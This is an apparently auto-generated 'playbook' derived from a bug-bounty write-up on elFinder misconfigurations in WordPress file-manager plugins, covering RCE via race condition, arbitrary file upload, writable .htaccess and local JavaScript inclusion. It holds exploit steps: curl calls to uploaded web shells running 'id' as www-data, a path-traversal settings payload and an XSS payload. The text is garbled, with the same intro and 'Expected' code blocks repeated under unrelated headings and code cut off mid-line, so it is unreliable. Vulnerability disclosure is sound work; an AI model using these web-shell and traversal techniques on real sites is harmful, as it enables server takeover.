# How I Found My First Vulnerabilities In 6 Different WordPress Plugins (Part 2)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-80F41B8C9EFE5904`
> Repository: siunam321/CTF-Writeups
> Original path: Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to the second and the final part of this writeup! Previously, I mentioned I found 7 vulnerabilities in WordPress plugin "Bit Form", 1 of which was duplicated. In this part, I'll share some common misconfiguration/mistakes in PHP library "elFinder", which ultimately led me to find 15+ vulnerabilities across 5 plugins that use the same PHP library. List of Vulnerabilities Note: Some reports are still in triage, I'll update the vulnerability list after public disclosure. Since many vulnerabilities share the exact same class of vulnerability and exploitation method, I'll only cover the following vulnerability classes and an unique vulnerability: Server-side vulnerabilities 1. RCE via race condition (Bit File Manager only) 2. Arbitrary file upload Client-side vulnerabilities 1. Local JavaScript file inclusion 2. Limited file upload (CSS injection and JavaScript files overwrite) Note:

## Concept

Welcome to the second and the final part of this writeup! Previously, I mentioned I found 7 vulnerabilities in WordPress plugin "Bit Form", 1 of which was duplicated. In this part, I'll share some common misconfiguration/mistakes in PHP library "elFinder", which ultimately led me to find 15+ vulnerabilities across 5 plugins that use the same PHP library. List of Vulnerabilities Note: Some reports are still in triage, I'll update the vulnerability list after public disclosure. Since many vulnerabilities share the exact same class of vulnerability and exploitation method, I'll only cover the following vulnerability classes and an unique vulnerability: Server-side vulnerabilities 1. RCE via race condition (Bit File Manager only) 2. Arbitrary file upload Client-side vulnerabilities 1. Local JavaScript file inclusion 2. Limited file upload (CSS injection and JavaScript files overwrite) Note:

## Objective

After I found many vulnerabilities in plugin "Bit Form", I have this thought: "If I can find tons of vulnerabilities in this plugin, surely this vendor's plugins should also have a very similar code pattern, right?" With this thought in mind, I started to dig deeper into different plugins that are developed by the vendor, Bit Apps. Eventually, I found plugin "Bit File Manager" is very interesting to me, as this plugin allows users to upload and edit files. Maybe I can find some high severity vulnerabilities like arbitrary file upload? Best File manager and Code editor plugin for WordPress. You can edit, upload, delete, copy, move, rename, archive and extract files with the file manager plugi

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Flawed/Missing Permission Check - [Bit File Manager: RCE via Race Condition](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-
- Flawed/Missing Permission Check - [Bit File Manager: RCE via Race Condition](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-
- Flawed/Missing Permission Check - [Bit File Manager: RCE via Race Condition](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-
- Flawed/Missing MIME Type Checking - [Bit File Manager](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-100-free-open-source-f

## Tools

burpsuite, curl, python, file, dig

## Phases

### exploitation: Flawed/Missing Permission Check - [Bit File Manager: RCE via Race Condition](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-60-655-unauthenticated-remote-code-execution-via-race-condition)

After I found many vulnerabilities in plugin "Bit Form", I have this thought: "If I can find tons of vulnerabilities in this plugin, surely this vendor's plugins should also have a very similar code pattern, right?" With this thought in mind, I started to dig deeper into different plugins that are developed by the vendor, Bit Apps. Eventually, I found plugin "Bit File Manager" is very interesting to me, as this plugin allows users to upload and edit files. Maybe I can find some high severity vul

```php
class FileEditValidator
{
    public function validate($cmd, &$args, $elfinder, $volume)
    {
        try {
            $this->checkPermission();
        } catch (PreCommandException $th) {
            return $th->getError();
        }

        $args['content'] = stripcslashes($args['content']); // Default wordpress slashing removed.

        // Checking syntax for PHP file.
        if (strpos($args['content'], 'checkSyntax($args['content']);
            } catch (PreCommandException $th) {
                return $th->getError();
            }
        }
    }
}
```

**Expected:** class FileEditValidator
{
    [...]
    public function checkSyntax($content)
    {
        [...]
        if (!\function_exists('exec')) {
            [...]
        } else {
            $tempFilePath   = FM_UPLOAD_BASE_DIR . 'temp.php';
            $fp             = fopen($tempFilePath, 'w+');
            fwrite($fp, $content);
            fclose($fp);
            exec('php -l ' . escapeshellarg($tempFilePath), $output, $return);
            [...]
        }
        [...]
    }
}
...
└> php --help
[...]
  -l               Syntax check only (lint)
...
// Upload dir path
if (!\defined('FM_WP_UPLOAD_DIR')) {
    \define('FM_WP_UPLOAD_DIR', wp_upload_dir());
}
[...]
// File manager upload dir basedir
\defined('FM_UPLOAD_BASE_DIR') || \define('FM_UPLOAD_BASE_DIR', FM_WP_UPLOAD_DIR['basedir'] . DS . 'file-manager');
...
class FileEditValidator
{
    [...]
    public function checkSyntax($content)
    {
        [...]
        if (!\function_exists('exec')) {
            [...]
        } else {
            [...]
            exec('php -l ' . escapeshellarg($tempFilePath), $output, $return);

            $errorMessages = [];
            foreach ($output as $result) {
                [...]

### exploitation: Flawed/Missing Permission Check - [Bit File Manager: RCE via Race Condition](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-60-655-unauthenticated-remote-code-execution-via-race-condition) (command 2)

After I found many vulnerabilities in plugin "Bit Form", I have this thought: "If I can find tons of vulnerabilities in this plugin, surely this vendor's plugins should also have a very similar code pattern, right?" With this thought in mind, I started to dig deeper into different plugins that are developed by the vendor, Bit Apps. Eventually, I found plugin "Bit File Manager" is very interesting to me, as this plugin allows users to upload and edit files. Maybe I can find some high severity vul

```php
final class FileManagerController
{
    /**
     * File Manager connector function
     *
     * @throws Exception
     */
    public function connector()
    {
        try {
            Plugin::instance()->accessControl()->checkPermission(sanitize_key($_REQUEST['cmd']));
            $finderProvider = new FileManagerProvider($this->getFinderOptions());
            $finderProvider->getFinder()->run();
        } catch (Exception $th) {
            // phpcs:ignore
            echo wp_json_encode(['error' => $th->getMessage()]);
        }

        wp_die();
    }
```

**Expected:** class FileEditValidator
{
    [...]
    public function checkSyntax($content)
    {
        [...]
        if (!\function_exists('exec')) {
            [...]
        } else {
            $tempFilePath   = FM_UPLOAD_BASE_DIR . 'temp.php';
            $fp             = fopen($tempFilePath, 'w+');
            fwrite($fp, $content);
            fclose($fp);
            exec('php -l ' . escapeshellarg($tempFilePath), $output, $return);
            [...]
        }
        [...]
    }
}
...
└> php --help
[...]
  -l               Syntax check only (lint)
...
// Upload dir path
if (!\defined('FM_WP_UPLOAD_DIR')) {
    \define('FM_WP_UPLOAD_DIR', wp_upload_dir());
}
[...]
// File manager upload dir basedir
\defined('FM_UPLOAD_BASE_DIR') || \define('FM_UPLOAD_BASE_DIR', FM_WP_UPLOAD_DIR['basedir'] . DS . 'file-manager');
...
class FileEditValidator
{
    [...]
    public function checkSyntax($content)
    {
        [...]
        if (!\function_exists('exec')) {
            [...]
        } else {
            [...]
            exec('php -l ' . escapeshellarg($tempFilePath), $output, $return);

            $errorMessages = [];
            foreach ($output as $result) {
                [...]

### exploitation: Flawed/Missing Permission Check - [Bit File Manager: RCE via Race Condition](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-60-655-unauthenticated-remote-code-execution-via-race-condition) (command 3)

After I found many vulnerabilities in plugin "Bit Form", I have this thought: "If I can find tons of vulnerabilities in this plugin, surely this vendor's plugins should also have a very similar code pattern, right?" With this thought in mind, I started to dig deeper into different plugins that are developed by the vendor, Bit Apps. Eventually, I found plugin "Bit File Manager" is very interesting to me, as this plugin allows users to upload and edit files. Maybe I can find some high severity vul

```php
class FileManagerProvider
{
    /**
     * Options for elFinder
     *
     * @var FinderOptions
     */
    private $_finderOptions;

    public function __construct(FinderOptions $finderOptions)
    {
        $this->_finderOptions = $finderOptions;
    }

    public function getFinder()
    {
        $finder = new elFinder($this->_finderOptions->getOptions());

        return new FinderConnector($finder);
    }
}
```

**Expected:** class FileEditValidator
{
    [...]
    public function checkSyntax($content)
    {
        [...]
        if (!\function_exists('exec')) {
            [...]
        } else {
            $tempFilePath   = FM_UPLOAD_BASE_DIR . 'temp.php';
            $fp             = fopen($tempFilePath, 'w+');
            fwrite($fp, $content);
            fclose($fp);
            exec('php -l ' . escapeshellarg($tempFilePath), $output, $return);
            [...]
        }
        [...]
    }
}
...
└> php --help
[...]
  -l               Syntax check only (lint)
...
// Upload dir path
if (!\defined('FM_WP_UPLOAD_DIR')) {
    \define('FM_WP_UPLOAD_DIR', wp_upload_dir());
}
[...]
// File manager upload dir basedir
\defined('FM_UPLOAD_BASE_DIR') || \define('FM_UPLOAD_BASE_DIR', FM_WP_UPLOAD_DIR['basedir'] . DS . 'file-manager');
...
class FileEditValidator
{
    [...]
    public function checkSyntax($content)
    {
        [...]
        if (!\function_exists('exec')) {
            [...]
        } else {
            [...]
            exec('php -l ' . escapeshellarg($tempFilePath), $output, $return);

            $errorMessages = [];
            foreach ($output as $result) {
                [...]

### exploitation: Flawed/Missing MIME Type Checking - [Bit File Manager](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager/bit-file-manager-100-free-open-source-file-manager-and-code-editor-for-wordpress-655-authenticated-subscriber-arbitrary-file-upload)

After reporting that vulnerability, it's also time to find another vulnerability! Since elFinder has command "upload", we can try to upload PHP files! But before we do that, we need to setup file manager access to role "Subscriber" and enable elFinder command "upload" to test this command: Note: The reason why we setup file manager access to role "Subscriber" is because we don't want to test the command in role "Administrator" or above. It's also because this kind of plugin, the developers WANTS

```bash
┌[siunam♥Mercury]-(~/Downloads)-[2025.01.08|10:59:37(HKT)]
└> echo -n '' > test.php
```

**Expected:** └> curl --get http://localhost/wp-content/uploads/file-manager/test.php --data 'cmd=id' 
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
class FileManagerProvider
{
    [...]
    public function getFinder()
    {
        $finder = new elFinder($this->_finderOptions->getOptions());

        return new FinderConnector($finder);
    }
}
...
class Options
{
    [...]
    public function getOptions()
    {
        $options = [];
        [...]
        return $options;
    }
}
...
[
    [...]
    "binds" => [...],
    "roots" => [
        [...],
        "uploadDeny" => ["application", "audio", "chemical", "font", "image", "message", "model", "video", "x-conference"],
        "uploadAllow" => ["text"],
        [...],
    ],
    [...]
]
...
abstract class elFinderVolumeDriver
{
    [...]
    public function mimeAccepted($mime, $mimes = null, $empty = true)
    {
        $mimes = is_array($mimes) ? $mimes : $this->onlyMimes;
        if (empty($mimes)) {
            return $empty;
        }
        return $mime == 'directory'
            || in_array('all', $mimes)
            || in_array('All', $mimes)
            || in_array($mime, $mimes)
            || in_array(substr($mime, 0, s

### exploitation: Flawed/Missing Filename Validation - [Advanced File Manager With Premium Add-on Advanced File Manager Shortcodes](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager-advanced/advanced-file-manager-528-authenticated-subscriber-arbitrary-file-upload)

Inside many different elFinder options, it has something called "acceptedName". This option aims to validate the filename. For instance, the option can be set like the following: When a client sends an "upload" elFinder command, it'll call the validName callback function to validate the upload filename. In this example, if the filename starts with a . character, it'll return false, which means the filename must NOT start with a . character. (true means valid) In Advanced File Manager with premiu

```php
function validName($name) {
    return strpos($name, ".") !== 0;
}

$options = array(
            "roots" => array(
                array( "acceptedName" => "validName" )
            ));
$connector = new elFinderConnector(new elFinder($options));
$connector->run();
```

**Expected:** class class_fma_shortcode_secure {
    [...]
    public function __construct() {
        add_action( 'wp_ajax_fma_load_shortcode_fma_secure', array(&$this, 'fma_load_shortcode_fma_ui'));
        add_action( 'wp_ajax_nopriv_fma_load_shortcode_fma_secure', array(&$this, 'fma_load_shortcode_fma_ui'));
        add_action( 'wp_ajax_fma_render_secure_auth', array(&$this, 'fma_render_secure_auth_callback'));
        add_action( 'wp_ajax_nopriv_fma_render_secure_visitor', array(&$this, 'fma_render_secure_visitor_callback'));
    }
}
...
$opts = array(
    'roots' => array(
        // Items volume
        array(
            [...]
            'acceptedName' => 'afmvalidName',
            [...]
    ),
    [...]
)
[...]
$fmaconnector = new elFinderConnector(new elFinder($opts));
$fmaconnector->run();
...
function sanitize_file_name( $filename ) {
    [...]
    $filename = trim( $filename, '.-_' );
    [...]
}
...
└> php -a
[...]
php > echo trim( ".htaccess", '.-_' );
htaccess

### exploitation: Flawed/Missing Filename Validation - [Advanced File Manager With Premium Add-on Advanced File Manager Shortcodes](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager-advanced/advanced-file-manager-528-authenticated-subscriber-arbitrary-file-upload) (command 2)

Inside many different elFinder options, it has something called "acceptedName". This option aims to validate the filename. For instance, the option can be set like the following: When a client sends an "upload" elFinder command, it'll call the validName callback function to validate the upload filename. In this example, if the filename starts with a . character, it'll return false, which means the filename must NOT start with a . character. (true means valid) In Advanced File Manager with premiu

```php
function afmvalidName($name) {
    if(!empty($name)) {
        $name = sanitize_file_name($name);
        if(strpos($name, '.php') || strpos($name, '.ini') || strpos($name, '.htaccess') || strpos($name, '.config')) {
            return false;
        } else {
            return strpos($name, '.') !== 0;
        }
    }
}
```

**Expected:** class class_fma_shortcode_secure {
    [...]
    public function __construct() {
        add_action( 'wp_ajax_fma_load_shortcode_fma_secure', array(&$this, 'fma_load_shortcode_fma_ui'));
        add_action( 'wp_ajax_nopriv_fma_load_shortcode_fma_secure', array(&$this, 'fma_load_shortcode_fma_ui'));
        add_action( 'wp_ajax_fma_render_secure_auth', array(&$this, 'fma_render_secure_auth_callback'));
        add_action( 'wp_ajax_nopriv_fma_render_secure_visitor', array(&$this, 'fma_render_secure_visitor_callback'));
    }
}
...
$opts = array(
    'roots' => array(
        // Items volume
        array(
            [...]
            'acceptedName' => 'afmvalidName',
            [...]
    ),
    [...]
)
[...]
$fmaconnector = new elFinderConnector(new elFinder($opts));
$fmaconnector->run();
...
function sanitize_file_name( $filename ) {
    [...]
    $filename = trim( $filename, '.-_' );
    [...]
}
...
└> php -a
[...]
php > echo trim( ".htaccess", '.-_' );
htaccess

### exploitation: Flawed/Missing Filename Validation - [Advanced File Manager With Premium Add-on Advanced File Manager Shortcodes](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager-advanced/advanced-file-manager-528-authenticated-subscriber-arbitrary-file-upload) (command 3)

Inside many different elFinder options, it has something called "acceptedName". This option aims to validate the filename. For instance, the option can be set like the following: When a client sends an "upload" elFinder command, it'll call the validName callback function to validate the upload filename. In this example, if the filename starts with a . character, it'll return false, which means the filename must NOT start with a . character. (true means valid) In Advanced File Manager with premiu

```php
function afmvalidName($name) {
    if([...]) {
        $name = sanitize_file_name($name);
        if(strpos($name, '.php') || strpos($name, '.ini') || strpos($name, '.htaccess') || strpos($name, '.config')) {
            return false;
        } else {
            return strpos($name, '.') !== 0;
        }
    }
}
```

**Expected:** class class_fma_shortcode_secure {
    [...]
    public function __construct() {
        add_action( 'wp_ajax_fma_load_shortcode_fma_secure', array(&$this, 'fma_load_shortcode_fma_ui'));
        add_action( 'wp_ajax_nopriv_fma_load_shortcode_fma_secure', array(&$this, 'fma_load_shortcode_fma_ui'));
        add_action( 'wp_ajax_fma_render_secure_auth', array(&$this, 'fma_render_secure_auth_callback'));
        add_action( 'wp_ajax_nopriv_fma_render_secure_visitor', array(&$this, 'fma_render_secure_visitor_callback'));
    }
}
...
$opts = array(
    'roots' => array(
        // Items volume
        array(
            [...]
            'acceptedName' => 'afmvalidName',
            [...]
    ),
    [...]
)
[...]
$fmaconnector = new elFinderConnector(new elFinder($opts));
$fmaconnector->run();
...
function sanitize_file_name( $filename ) {
    [...]
    $filename = trim( $filename, '.-_' );
    [...]
}
...
└> php -a
[...]
php > echo trim( ".htaccess", '.-_' );
htaccess

### exploitation: Writable `.htaccess` in "attributes" Option - [Advanced File Manager](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager-advanced/advanced-file-manager-5212-5213-authenticated-subscriber-arbitrary-file-upload)

In elFinder options, the "attributes" option allows the developers to set different files and folders' permission, such as setting a file to read-only. In class class_fma_connector method fma_local_file_system, if setting enable_htaccess is set to 1, it'll set .htaccess file to be readable and writable: In elFinder's "put" command, if the file is writable, the client can edit that file: So... If enable_htaccess is set to 1, we should be able to edit an existence .htaccess file. As I mentioned pr

```bash
┌[siunam♥Mercury]-(~/Downloads)-[2025.01.08|19:45:27(HKT)]
└> echo -n ';;' > webshell.txt
```

**Expected:** class class_fma_connector
{
    [...]
    public function fma_local_file_system() {
        [...]
        if(isset($settings['enable_htaccess']) && !empty($settings['enable_htaccess']) && $settings['enable_htaccess'] == '1') {
            $hide_htaccess = array(
                'pattern' => '/.htaccess/',
                'read' => true,
                'write' => true,
                'hidden' => false,
                'locked' => false
            );	
        }
        [...]
        $opts = array(
                'roots' => array(
                    // Items volume
                    array(
                        [...]
                        'attributes' => array(
                           [...]
                           $hide_htaccess
                        )
                    ),
                    [...]
                )
        );
        [...]
        // run elFinder
        $fmaconnector = new elFinderConnector(new elFinder($opts));
        $fmaconnector->run();
       
...
abstract class elFinderVolumeDriver
{
    [...]
    public function putContents($hash, $content)
    {
        [...]
        if (!$file['write']) {
            return $this->setError(elFinder::ER

### exploitation: Writable `.htaccess` in "attributes" Option - [Advanced File Manager](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/file-manager-advanced/advanced-file-manager-5212-5213-authenticated-subscriber-arbitrary-file-upload) (command 2)

In elFinder options, the "attributes" option allows the developers to set different files and folders' permission, such as setting a file to read-only. In class class_fma_connector method fma_local_file_system, if setting enable_htaccess is set to 1, it'll set .htaccess file to be readable and writable: In elFinder's "put" command, if the file is writable, the client can edit that file: So... If enable_htaccess is set to 1, we should be able to edit an existence .htaccess file. As I mentioned pr

```bash
└> curl --get http://localhost/wp-content/plugins/file-manager-advanced/application/library/files/webshell.txt --data 'cmd=id'
;;uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Expected:** class class_fma_connector
{
    [...]
    public function fma_local_file_system() {
        [...]
        if(isset($settings['enable_htaccess']) && !empty($settings['enable_htaccess']) && $settings['enable_htaccess'] == '1') {
            $hide_htaccess = array(
                'pattern' => '/.htaccess/',
                'read' => true,
                'write' => true,
                'hidden' => false,
                'locked' => false
            );	
        }
        [...]
        $opts = array(
                'roots' => array(
                    // Items volume
                    array(
                        [...]
                        'attributes' => array(
                           [...]
                           $hide_htaccess
                        )
                    ),
                    [...]
                )
        );
        [...]
        // run elFinder
        $fmaconnector = new elFinderConnector(new elFinder($opts));
        $fmaconnector->run();
       
...
abstract class elFinderVolumeDriver
{
    [...]
    public function putContents($hash, $content)
    {
        [...]
        if (!$file['write']) {
            return $this->setError(elFinder::ER

### analysis: No Path Validation in Loading elFinder Locale Script - [FileOrganizer: Local JavaScript File Inclusion](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/fileorganizer/fileorganizer-114-authenticated-administrator-local-javascript-file-inclusion)

Since elFinder uses jQuery for the UI, now it's a great time to review some misconfigurations/mistakes on the client-side! During finding exact same vulnerabilities across 5 different WordPress plugins that are using elFinder library, I've been thinking this: "Does anyone ever reported a vulnerability related to common misconfiguration/mistake in elFinder?" I then decided to check out the most popular file manager plugin, "File Manager" (Formaly known as "WP File Manager"). One vulnerability cau

Documented artifact:
- 'lang' => isset($_GET['lang']) ? sanitize_text_field(htmlentities($_GET['lang'])) : (($wp_fm_lang !== false) ? $wp_fm_lang : 'en'),
+ 'lang' => isset($_GET['lang']) && in_array(sanitize_text_field(htmlentities($_GET['lang'])), $this->fm_languages()) ? sanitize_text_field(htmlentities($_GET['lang'])) : (($wp_fm_lang !== false) ? $wp_fm_lang : 'en'),

**Expected:** function fileorganizer_page_handler(){
    [...]
    // Load Language dynamically
    if(!empty($fileorganizer->options['default_lang']) && $fileorganizer->options['default_lang'] != 'en') {
        wp_register_script( 'forg-lang', FILEORGANIZER_URL .'/manager/js/i18n/elfinder.'.$fileorganizer->options['default_lang'].'.js', array('jquery'), FILEORGANIZER_VERSION);
    }
    [...]
}
...
function fileorganizer_settings_page(){
    [...]
    if(isset($_POST['save_settings'])){
        $options['default_lang'] = fileorganizer_optpost('default_lang');
        [...]
        if(update_option( 'fileorganizer_options', $options )){
            fileorganizer_notify(__('Settings saved successfully.'));
        }
        [...]
    }
}
...
function fileorganizer_optpost($name, $default = ''){
    if(!empty($_POST[$name])){
        return fileorganizer_clean($_POST[$name]);
    }
    
    return $default;	
}
[...]
function fileorganizer_clean($var){
    if(is_array($var) || is_object($var)){
        $var = map_deep($var, 'wp_unslash');
        return map_deep($var, 'sanitize_text_field');
    }
    
    if(is_scalar($var)){
        $var = wp_unslash($var);
        return sanitize_text_field($va

### analysis: No Path Validation in Loading elFinder Locale Script - [FileOrganizer: Local JavaScript File Inclusion](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/fileorganizer/fileorganizer-114-authenticated-administrator-local-javascript-file-inclusion) (command 2)

Since elFinder uses jQuery for the UI, now it's a great time to review some misconfigurations/mistakes on the client-side! During finding exact same vulnerabilities across 5 different WordPress plugins that are using elFinder library, I've been thinking this: "Does anyone ever reported a vulnerability related to common misconfiguration/mistake in elFinder?" I then decided to check out the most popular file manager plugin, "File Manager" (Formaly known as "WP File Manager"). One vulnerability cau

```bash
┌[siunam♥Mercury]-(~/Downloads)-[2025.01.08|21:30:21(HKT)]
└> echo -n 'alert(document.domain)' > payload.js
```

**Expected:** function fileorganizer_page_handler(){
    [...]
    // Load Language dynamically
    if(!empty($fileorganizer->options['default_lang']) && $fileorganizer->options['default_lang'] != 'en') {
        wp_register_script( 'forg-lang', FILEORGANIZER_URL .'/manager/js/i18n/elfinder.'.$fileorganizer->options['default_lang'].'.js', array('jquery'), FILEORGANIZER_VERSION);
    }
    [...]
}
...
function fileorganizer_settings_page(){
    [...]
    if(isset($_POST['save_settings'])){
        $options['default_lang'] = fileorganizer_optpost('default_lang');
        [...]
        if(update_option( 'fileorganizer_options', $options )){
            fileorganizer_notify(__('Settings saved successfully.'));
        }
        [...]
    }
}
...
function fileorganizer_optpost($name, $default = ''){
    if(!empty($_POST[$name])){
        return fileorganizer_clean($_POST[$name]);
    }
    
    return $default;	
}
[...]
function fileorganizer_clean($var){
    if(is_array($var) || is_object($var)){
        $var = map_deep($var, 'wp_unslash');
        return map_deep($var, 'sanitize_text_field');
    }
    
    if(is_scalar($var)){
        $var = wp_unslash($var);
        return sanitize_text_field($va

### analysis: No Path Validation in Loading elFinder Locale Script - [FileOrganizer: Local JavaScript File Inclusion](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/fileorganizer/fileorganizer-114-authenticated-administrator-local-javascript-file-inclusion) (command 3)

Since elFinder uses jQuery for the UI, now it's a great time to review some misconfigurations/mistakes on the client-side! During finding exact same vulnerabilities across 5 different WordPress plugins that are using elFinder library, I've been thinking this: "Does anyone ever reported a vulnerability related to common misconfiguration/mistake in elFinder?" I then decided to check out the most popular file manager plugin, "File Manager" (Formaly known as "WP File Manager"). One vulnerability cau

```javascript
document.querySelector("select[name=default_lang]").selectedOptions[0].value = "/../../../../../../../../payload";
document.querySelector("input[name=save_settings]").click();
```

**Expected:** function fileorganizer_page_handler(){
    [...]
    // Load Language dynamically
    if(!empty($fileorganizer->options['default_lang']) && $fileorganizer->options['default_lang'] != 'en') {
        wp_register_script( 'forg-lang', FILEORGANIZER_URL .'/manager/js/i18n/elfinder.'.$fileorganizer->options['default_lang'].'.js', array('jquery'), FILEORGANIZER_VERSION);
    }
    [...]
}
...
function fileorganizer_settings_page(){
    [...]
    if(isset($_POST['save_settings'])){
        $options['default_lang'] = fileorganizer_optpost('default_lang');
        [...]
        if(update_option( 'fileorganizer_options', $options )){
            fileorganizer_notify(__('Settings saved successfully.'));
        }
        [...]
    }
}
...
function fileorganizer_optpost($name, $default = ''){
    if(!empty($_POST[$name])){
        return fileorganizer_clean($_POST[$name]);
    }
    
    return $default;	
}
[...]
function fileorganizer_clean($var){
    if(is_array($var) || is_object($var)){
        $var = map_deep($var, 'wp_unslash');
        return map_deep($var, 'sanitize_text_field');
    }
    
    if(is_scalar($var)){
        $var = wp_unslash($var);
        return sanitize_text_field($va

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Bug-Bounty/Wordfence/how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
